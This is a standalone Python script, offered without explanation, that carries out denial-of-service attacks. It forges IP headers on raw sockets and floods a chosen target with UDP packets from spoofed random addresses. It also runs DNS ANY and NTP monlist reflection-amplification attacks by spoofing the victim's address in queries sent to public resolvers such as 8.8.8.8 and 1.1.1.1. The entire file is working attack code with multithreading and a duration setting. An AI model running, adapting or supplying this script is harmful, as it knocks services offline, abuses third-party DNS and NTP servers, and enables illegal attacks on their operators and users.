#!/usr/bin/env python3
import socket, struct, random, sys, time, os

TARGET = sys.argv[1]
PORT = int(sys.argv[2])
DUR = int(sys.argv[3])
MODE = sys.argv[4] if len(sys.argv) > 4 else "udp"
THREADS = int(os.environ.get("THREADS", "12"))
STOP = time.time() + DUR

SERVERS = ["8.8.8.8", "1.1.1.1", "9.9.9.9", "8.8.4.4", "208.67.222.222"]
if os.path.exists("resolvers.txt"):
    SERVERS = [l.strip() for l in open("resolvers.txt") if l.strip() and not l.startswith("#")]

DOMAINS = ["isc.org", "yahoo.com", "baidu.com", "yandex.ru", "mail.ru"]
NTP = b"\x17\x00\x03\x2a" + b"\x00" * 44

def csum(d):
    if len(d) & 1:
        d += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(d) // 2), d))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF

def iphdr(src, dst, proto, total):
    b = struct.pack("!BBHHHBBH4s4s", 0x45, 0, total, random.randint(0, 0xFFFF),
                    0, 64, proto, 0, socket.inet_aton(src), socket.inet_aton(dst))
    return b[:10] + struct.pack("!H", csum(b)) + b[12:]

def udpseg(src, dst, sport, dport, pl):
    ph = socket.inet_aton(src) + socket.inet_aton(dst) + struct.pack("!BBH", 0, 17, 8 + len(pl))
    h = struct.pack("!HHHH", sport, dport, 8 + len(pl), 0)
    c = csum(ph + h + pl)
    return struct.pack("!HHHH", sport, dport, 8 + len(pl), c) + pl

def dnsq():
    q = struct.pack("!HHHHHH", random.randint(0, 0xFFFF), 0x0100, 1, 0, 0, 0)
    q += bytes([random.randint(4, 12)]) + os.urandom(6).hex().encode()[:12]
    for p in random.choice(DOMAINS).split("."):
        q += bytes([len(p)]) + p.encode()
    return q + b"\x00" + struct.pack("!HH", 255, 1)

def worker():
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    while time.time() < STOP:
        try:
            if MODE == "dnsamp":
                src, dst, dp, pl = TARGET, random.choice(SERVERS), 53, dnsq()
            elif MODE == "ntpamp":
                src, dst, dp, pl = TARGET, random.choice(SERVERS), 123, NTP
            else:
                src = ".".join(str(random.randint(1, 254)) for _ in range(4))
                dst, dp = TARGET, PORT
                pl = os.urandom(random.choice((64, 512, 1024, 1400)))
            seg = udpseg(src, dst, random.randint(1024, 65535), dp, pl)
            s.sendto(iphdr(src, dst, 17, 20 + len(seg)) + seg, (dst, 0))
        except OSError:
            pass

for _ in range(THREADS):
    __import__("threading").Thread(target=worker, daemon=True).start()
while time.time() < STOP:
    time.sleep(1)